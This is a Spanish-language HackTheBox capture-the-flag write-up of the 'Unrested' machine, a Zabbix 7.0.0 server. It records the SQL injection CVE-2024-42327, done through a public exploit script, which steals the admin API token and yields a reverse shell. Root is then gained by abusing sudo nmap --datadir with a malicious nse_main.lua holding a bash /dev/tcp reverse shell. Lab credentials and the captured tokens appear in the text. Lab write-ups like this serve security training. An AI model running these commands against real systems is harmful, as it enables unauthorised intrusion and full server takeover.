---
icon: linux
---

# Unrested

### Resumen

#### Detalles

| Campo                 | Detalle        |
| --------------------- | -------------- |
| **Nombre**            | Unrested       |
| **Sistema Operativo** | Linux          |
| **Plataforma**        | HackTheBox     |
| **Fecha**             | 05/12/2026     |
| **IP Objetivo**       | 10.129.231.176 |

#### Executive Summary

La máquina **Unrested** es un servidor Linux con una instalación de **Zabbix 7.0.0** que se comprometió por completo partiendo de unas credenciales de bajo privilegio facilitadas por la plataforma (`matthew`).

La versión de Zabbix era vulnerable a una **SQL Injection** en su API (**CVE-2024-42327**), que permitió a un usuario sin privilegios extraer el token de API del administrador. Con ese token se ejecutaron comandos en el servidor a través de la propia API y se obtuvo una reverse shell como el usuario `zabbix`.

El usuario `zabbix` podía ejecutar **nmap** como **root** mediante `sudo`. Aunque un wrapper bloqueaba las opciones habituales de escalada (`--interactive`, `--script`, `-iL`), no filtraba `--datadir`, lo que permitió cargar un `nse_main.lua` malicioso y obtener una shell como **root**.

**Impacto:** compromiso total del servidor, incluyendo acceso como root, debido a una versión de Zabbix sin parchear y a una regla de `sudo` demasiado permisiva sobre nmap.

#### Técnicas

* SQL Injection (time-based, CVE-2024-42327)
* Zabbix Abuse (CVE-2024-42327)
* Sudo Abuse (nmap --datadir)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering y detección de servicios y versiones

```bash
sudo nmap -sSCV -Pn -n --max-rate 5000 -p- 10.129.231.176
```

| Puerto    | Servicio     | Versión                                                       |
| --------- | ------------ | ------------------------------------------------------------- |
| 22/tcp    | ssh          | OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0) |
| 80/tcp    | http         | Apache httpd 2.4.52 ((Ubuntu))                                |
| 10050/tcp | Zabbix       |                                                               |
| 10051/tcp | Zabbix (SSL) |                                                               |

Los puertos 10050 y 10051 identifican la máquina como un servidor de monitorización **Zabbix**.

#### Enumeration

##### Web

La plataforma facilita unas credenciales iniciales para Zabbix:

* _Username_: `matthew`
* _Password_: `96qzn0h2e1k3`

Se accedió al panel en `/zabbix/` con dichas credenciales. El pie de página y el widget **System information** revelaron la versión **Zabbix 7.0.0**.

<figure><img src="../../../.gitbook/assets/Panel de Zabbix.png" alt="Panel de Zabbix"><figcaption><p>Panel de Zabbix con la versión 7.0.0 visible en el pie de página</p></figcaption></figure>

**Resultado:** La versión 7.0.0 es vulnerable a **CVE-2024-42327**, una SQL Injection en la API accesible por cualquier usuario autenticado.

### Explotación

#### Foothold

**Reference**: <a href="https://github.com/godylockz/CVE-2024-42327" target="_blank">https://github.com/godylockz/CVE-2024-42327</a>

* **Vulnerabilidad:** SQL Injection time-based en la API de Zabbix (CVE-2024-42327) > Robo del token de API del administrador > RCE
* **Exploit:** <a href="https://github.com/godylockz/CVE-2024-42327" target="_blank">https://github.com/godylockz/CVE-2024-42327</a>
* **Procedimiento:**

1. **Explotación de CVE-2024-42327**: el exploit se autentica como `matthew`, extrae mediante la SQL Injection el token de API del administrador, obtiene el ID del host `Zabbix server` y, con el token de administrador, ejecuta una reverse shell en el servidor.

```bash
python3 zabbix_privesc.py -t http://10.129.231.176/zabbix/ -u 'matthew' -p '96qzn0h2e1k3' --listen-ip tun0 --listen-port 9401
```

```
[*] Login successful! matthew API auth token: 19fdbb2a526c844b0b60cb23fbb349cd
[*] Extracting admin API auth token: 80ba8e4b4af64f59d604abde878cf619
[*] host.get response: {'jsonrpc': '2.0', 'result': [{'hostid': '10084', 'host': 'Zabbix server', 'interfaces': [{'interfaceid': '1'}]}], 'id': 1}
[*] Starting listener and sending reverse shell ...
Connection received on 10.129.231.176 55908
zabbix@unrested:/$
```

<figure><img src="../../../.gitbook/assets/Exploit CVE-2024-42327.png" alt="Exploit CVE-2024-42327"><figcaption><p>Ejecución del exploit y reverse shell como zabbix</p></figcaption></figure>

Se obtuvo el token de administrador: `80ba8e4b4af64f59d604abde878cf619`

Se obtuvo una shell como el usuario `zabbix`:

```bash
id
```

```
uid=114(zabbix) gid=121(zabbix) groups=121(zabbix)
```

* **Evidencia:** (`user.txt`)

<figure><img src="../../../.gitbook/assets/user.txt (1).png" alt="user.txt"><figcaption><p>Flag de usuario</p></figcaption></figure>

#### Privesc

* **Vulnerabilidad:** Sudo Abuse (`nmap` ejecutable como root sin contraseña, con un wrapper que no filtra `--datadir`)
* **Procedimiento:**

1. **Enumeración de permisos sudo**: el usuario `zabbix` puede ejecutar `nmap` con cualquier argumento como root.

```bash
sudo -l
```

```
User zabbix may run the following commands on unrested:
    (ALL : ALL) NOPASSWD: /usr/bin/nmap *
```

2. **Comprobación de las técnicas de GTFOBins**: se probaron el modo interactivo, la carga de un script NSE con `--script` y la lectura de ficheros con `-iL`. Las tres opciones estaban bloqueadas por un wrapper.

```bash
sudo nmap --interactive
sudo nmap --script /tmp/rootme.nse
sudo nmap -iL /etc/shadow
```

```
Interactive mode is disabled for security reasons.
File input mode is disabled for security reasons.
File input mode is disabled for security reasons.
```

3. **Análisis con linpeas**: linpeas detectó que el wrapper filtraba `--script` pero no `--datadir`, y que el resto de argumentos se reenviaban a nmap.

```bash
./linpeas.sh
```

```
Sudo Nmap wrapper NSE data-loader review candidate: /usr/bin/nmap (--script filter seen, --datadir filter not seen, argv forwarded; verify effective policy, wrapper logic, Nmap version, and MAC policy)
```

4. **Abuso de `--datadir` con un `nse_main.lua` malicioso**: nmap carga `nse_main.lua` desde su directorio de datos al ejecutar scripts NSE (`-sC`). Se crea uno propio en `/tmp` con una reverse shell y se indica a nmap que use `/tmp` como directorio de datos.

```bash
# Máquina víctima
echo 'os.execute("/bin/bash -c '\''bash -i >& /dev/tcp/10.10.14.108/9402 0>&1'\''")' > /tmp/nse_main.lua
sudo nmap --datadir=/tmp/ -sC localhost
```

```bash
# Máquina atacante
rlwrap -Acr netcat -lvnp 9402
```

Se obtuvo una shell como `root`.

* **Evidencia:** (`root.txt`)

<figure><img src="../../../.gitbook/assets/root.txt (1).png" alt="root.txt"><figcaption><p>Shell como root y flag root.txt</p></figcaption></figure>
